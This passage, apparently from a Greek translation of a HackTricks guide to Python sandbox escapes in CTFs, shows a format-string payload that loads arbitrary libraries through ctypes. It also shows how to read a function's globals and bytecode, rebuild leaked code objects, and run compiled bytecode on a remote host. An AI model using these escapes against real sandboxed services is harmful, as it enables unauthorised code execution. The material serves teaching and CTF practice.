Ωστόσο, είναι δυνατό να χρησιμοποιηθεί το `[]`. Επομένως, αν μια συνηθισμένη βιβλιοθήκη Python διαθέτει μέθοδο **`__getitem__`** ή **`__getattr__`** που εκτελεί αυθαίρετο κώδικα, είναι δυνατό να γίνει κατάχρηση αυτών των μεθόδων για την επίτευξη RCE.

Αναζητώντας στην Python ένα τέτοιο gadget, η ανάρτηση προτείνει αυτό το [**ερώτημα αναζήτησης στο GitHub**](https://github.com/search?q=repo%3Apython%2Fcpython+%2Fdef+%28__getitem__%7C__getattr__%29%2F+path%3ALib%2F+-path%3ALib%2Ftest%2F&type=code). Εκεί βρήκε αυτό το [ένα](https://github.com/python/cpython/blob/43303e362e3a7e2d96747d881021a14c7f7e3d0b/Lib/ctypes/__init__.py#L463):

```python
class LibraryLoader(object):
    def __init__(self, dlltype):
        self._dlltype = dlltype

    def __getattr__(self, name):
        if name[0] == '_':
            raise AttributeError(name)
        try:
            dll = self._dlltype(name)
        except OSError:
            raise AttributeError(name)
        setattr(self, name, dll)
        return dll

    def __getitem__(self, name):
        return getattr(self, name)

cdll = LibraryLoader(CDLL)
pydll = LibraryLoader(PyDLL)
```

Αυτό το εργαλείο επιτρέπει τη **φόρτωση μιας βιβλιοθήκης από τον δίσκο**. Επομένως, χρειάζεται με κάποιον τρόπο να **γράψουμε ή να ανεβάσουμε τη βιβλιοθήκη που θα φορτωθεί** στον διακομιστή-στόχο, σωστά μεταγλωττισμένη.

```python
'{i.find.__globals__[so].mapperlib.sys.modules[ctypes].cdll[/path/to/file]}'
```

Η πρόκληση εκμεταλλεύεται στην πραγματικότητα μια άλλη ευπάθεια του διακομιστή, η οποία επιτρέπει τη δημιουργία αυθαίρετων αρχείων στον δίσκο του διακομιστή.

## <span class="translation-source-anchor" id="dissecting-python-objects"></span>Ανάλυση αντικειμένων Python

> [!TIP]
> Αν θέλετε να **μάθετε** σε βάθος για τον **bytecode της Python** , διαβάστε αυτήν την **εξαιρετική** ανάρτηση σχετικά με το θέμα: [**https://towardsdatascience.com/understanding-python-bytecode-e7edaae8734d**](https://towardsdatascience.com/understanding-python-bytecode-e7edaae8734d)

Σε ορισμένα CTF μπορεί να σας δοθεί το όνομα μιας **προσαρμοσμένης συνάρτησης όπου βρίσκεται η σημαία** και να χρειαστεί να εξετάσετε τα **εσωτερικά** της **συνάρτησης** για να την εξαγάγετε.

Αυτή είναι η συνάρτηση που πρέπει να εξετάσετε:

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    if some_input == var2:
        return "THIS-IS-THE-FALG!"
    else:
        return "Nope"
```

#### <span class="translation-source-anchor" id="dir"></span>κατάλογος

```python
dir() #General dir() to find what we have loaded
['__builtins__', '__doc__', '__name__', '__package__', 'b', 'bytecode', 'code', 'codeobj', 'consts', 'dis', 'filename', 'foo', 'get_flag', 'names', 'read', 'x']
dir(get_flag) #Get info tof the function
['__call__', '__class__', '__closure__', '__code__', '__defaults__', '__delattr__', '__dict__', '__doc__', '__format__', '__get__', '__getattribute__', '__globals__', '__hash__', '__init__', '__module__', '__name__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', 'func_closure', 'func_code', 'func_defaults', 'func_dict', 'func_doc', 'func_globals', 'func_name']
```

#### <span class="translation-source-anchor" id="globals"></span>καθολικές μεταβλητές

`__globals__` και `func_globals` (ίδια λειτουργία): Λαμβάνει το καθολικό περιβάλλον. Στο παράδειγμα μπορείτε να δείτε ορισμένες εισαγόμενες ενότητες, μερικές καθολικές μεταβλητές και τις τιμές τους:

```python
get_flag.func_globals
get_flag.__globals__
{'b': 3, 'names': ('open', 'read'), '__builtins__': <module '__builtin__' (built-in)>, 'codeobj': <code object <module> at 0x7f58c00b26b0, file "noname", line 1>, 'get_flag': <function get_flag at 0x7f58c00b27d0>, 'filename': './poc.py', '__package__': None, 'read': <function read at 0x7f58c00b23d0>, 'code': <type 'code'>, 'bytecode': 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S', 'consts': (None, './poc.py', 'r'), 'x': <unbound method catch_warnings.__init__>, '__name__': '__main__', 'foo': <function foo at 0x7f58c020eb50>, '__doc__': None, 'dis': <module 'dis' from '/usr/lib/python2.7/dis.pyc'>}

#If you have access to some variable value
CustomClassObject.__class__.__init__.__globals__
```

[**Δείτε εδώ περισσότερους τρόπους λήψης καθολικών μεταβλητών**](#globals-and-locals)

### <span class="translation-source-anchor" id="accessing-the-function-code"></span>**Πρόσβαση στον κώδικα της συνάρτησης**

**`__code__`** και `func_code`: Μπορείτε να **προσπελάσετε** αυτό το **χαρακτηριστικό** της συνάρτησης για να **λάβετε το αντικείμενο κώδικα** της.

```python
# In our current example
get_flag.__code__
<code object get_flag at 0x7f9ca0133270, file "<stdin>", line 1

# Compiling some python code
compile("print(5)", "", "single")
<code object <module> at 0x7f9ca01330c0, file "", line 1>

#Get the attributes of the code object
dir(get_flag.__code__)
['__class__', '__cmp__', '__delattr__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__', '__gt__', '__hash__', '__init__', '__le__', '__lt__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', 'co_argcount', 'co_cellvars', 'co_code', 'co_consts', 'co_filename', 'co_firstlineno', 'co_flags', 'co_freevars', 'co_lnotab', 'co_name', 'co_names', 'co_nlocals', 'co_stacksize', 'co_varnames']
```

### <span class="translation-source-anchor" id="getting-code-information"></span>Λήψη πληροφοριών κώδικα

```python
# Another example
s = '''
a = 5
b = 'text'
def f(x):
    return x
f(5)
'''
c=compile(s, "", "exec")

# __doc__: Get the description of the function, if any
print.__doc__

# co_consts: Constants
get_flag.__code__.co_consts
(None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

c.co_consts #Remember that the exec mode in compile() generates a bytecode that finally returns None.
(5, 'text', <code object f at 0x7f9ca0133540, file "", line 4>, 'f', None

# co_names: Names used by the bytecode which can be global variables, functions, and classes or also attributes loaded from objects.
get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**Αποσυναρμολόγηση μιας συνάρτησης**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

Σημειώστε ότι **αν δεν μπορείτε να εισαγάγετε το `dis` στο sandbox της Python** , μπορείτε να λάβετε τον **bytecode** της συνάρτησης (`get_flag.func_code.co_code`) και να τον **αποσυναρμολογήσετε** τοπικά. Δεν θα δείτε τις τιμές των μεταβλητών που φορτώνονται (`LOAD_CONST`), αλλά μπορείτε να τις συμπεράνετε από το (`get_flag.func_code.co_consts`), επειδή το `LOAD_CONST` δείχνει επίσης τη μετατόπιση της μεταβλητής που φορτώνεται.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Μεταγλώττιση Python

Τώρα, ας υποθέσουμε ότι με κάποιον τρόπο μπορείτε να **εξαγάγετε τις πληροφορίες μιας συνάρτησης που δεν μπορείτε να εκτελέσετε** , αλλά **χρειάζεται** να την **εκτελέσετε** .\
Όπως στο ακόλουθο παράδειγμα, **μπορείτε να προσπελάσετε το αντικείμενο κώδικα** αυτής της συνάρτησης, αλλά διαβάζοντας μόνο την αποσυναρμολόγηση **δεν γνωρίζετε πώς να υπολογίσετε τη σημαία** (_φανταστείτε μια πιο σύνθετη συνάρτηση `calc_flag`_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Δημιουργία του αντικειμένου κώδικα

Πρώτα απ’ όλα, πρέπει να μάθουμε **πώς να δημιουργούμε και να εκτελούμε ένα αντικείμενο κώδικα** , ώστε να δημιουργήσουμε ένα για την εκτέλεση της συνάρτησης που διέρρευσε:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Ανάλογα με την έκδοση της Python, οι **παράμετροι** του `code_type` μπορεί να έχουν **διαφορετική σειρά**. Ο καλύτερος τρόπος για να μάθετε τη σειρά των παραμέτρων στην έκδοση Python που χρησιμοποιείτε είναι να εκτελέσετε:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Αναδημιουργία μιας συνάρτησης που διέρρευσε

> [!WARNING]
> Στο ακόλουθο παράδειγμα, θα πάρουμε απευθείας από το αντικείμενο κώδικα της συνάρτησης όλα τα δεδομένα που χρειάζονται για την αναδημιουργία της. Σε ένα **πραγματικό παράδειγμα**, όλες οι **τιμές** για την εκτέλεση της συνάρτησης **`code_type`** είναι αυτές που **θα χρειαστεί να διαρρεύσουν**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Παράκαμψη αμυντικών μηχανισμών

Στα προηγούμενα παραδείγματα, στην αρχή αυτής της ανάρτησης, μπορείτε να δείτε **πώς να εκτελέσετε οποιονδήποτε κώδικα Python χρησιμοποιώντας τη συνάρτηση `compile`**. Αυτό είναι ενδιαφέρον, επειδή μπορείτε να **εκτελέσετε ολόκληρα σκριπτ** , με βρόχους και όλα τα σχετικά, σε **μία γραμμή** (και θα μπορούσαμε να κάνουμε το ίδιο χρησιμοποιώντας την **`exec`**).\
Τέλος πάντων, μερικές φορές μπορεί να φανεί χρήσιμο να **δημιουργήσετε** ένα **μεταγλωττισμένο αντικείμενο** σε ένα τοπικό μηχάνημα και να το εκτελέσετε στο **μηχάνημα του CTF** (για παράδειγμα, επειδή δεν διαθέτουμε τη συνάρτηση `compiled` στο CTF).

Για παράδειγμα, ας μεταγλωττίσουμε και ας εκτελέσουμε χειροκίνητα μια συνάρτηση που διαβάζει το _./poc.py_:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Αν δεν μπορείτε να αποκτήσετε πρόσβαση στην `eval` ή στην `exec`, θα μπορούσατε να δημιουργήσετε μια **κατάλληλη συνάρτηση**, αλλά η απευθείας κλήση της συνήθως θα αποτύχει με το μήνυμα: _ο κατασκευαστής δεν είναι προσβάσιμος σε περιορισμένη λειτουργία_. Επομένως, χρειάζεστε μια **συνάρτηση εκτός του περιορισμένου περιβάλλοντος για να καλέσει αυτήν τη συνάρτηση.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Απομεταγλώττιση μεταγλωττισμένης Python

Με εργαλεία όπως το [**https://www.decompiler.com/**](https://www.decompiler.com) μπορεί κανείς να **απομεταγλωττίσει** δοσμένο μεταγλωττισμένο κώδικα Python.

**Δείτε αυτό το εκπαιδευτικό υλικό**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Διάφορα για την Python

### <span class="translation-source-anchor" id="assert"></span>Ισχυρισμός

Η Python που εκτελείται με βελτιστοποιήσεις μέσω της παραμέτρου `-O` αφαιρεί τις δηλώσεις assert και κάθε κώδικα που εξαρτάται από την τιμή του **debug**.\
Επομένως, έλεγχοι όπως ο παρακάτω:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

θα παρακαμφθούν

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Διαφυγή από το περιβάλλον απομόνωσης της Python - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Διαφυγή από περιβάλλον απομόνωσης της Python (αναφορά προκριματικών NdH 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Διαφυγή από το «περιβάλλον απομόνωσης» της Python](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Η eval είναι πράγματι επικίνδυνη](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Πώς οι δηλώσεις assert μπορούν να σας κάνουν να πέσετε θύμα χάκερ](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (Εκτέλεση απομακρυσμένου κώδικα μέσω αξιολόγησης εκφράσεων στο ReportLab rl_safe_eval) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC και τεχνική ανάλυση](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – Εκμετάλλευση του xhtml2pdf/ReportLab CVE-2023-33733 για απόκτηση δυνατότητας εκτέλεσης απομακρυσμένου κώδικα](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Εκτέλεση απομακρυσμένου κώδικα μέσω Mirth Connect XStream, παραβίαση κατακερματισμένων κωδικών Mirth και κλιμάκωση προνομίων μέσω αξιολόγησης συμβολοσειράς f της Flask](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: λύσεις των συγγραφέων (Αγγλικά)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Η ανατομία μιας απομακρυσμένης εκτέλεσης κώδικα (RCE) σε LLM - Ιστολόγιο έρευνας απειλών της CyberArk](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024: λύσεις των συγγραφέων](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Ευπάθεια στη μέθοδο str.format() της Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 Κουτί-δέντρο](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - Σκέψεις - Pickle](https://checkoway.net/musings/pickle)
- [17] [Παραβιάζοντας το περιβάλλον απομόνωσης Python MCP του AWS](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - Αντιστοίχιση δομικών μοτίβων: Προδιαγραφή](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Τεκμηρίωση Python - Ενσωματωμένες συναρτήσεις: `eval()` και `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
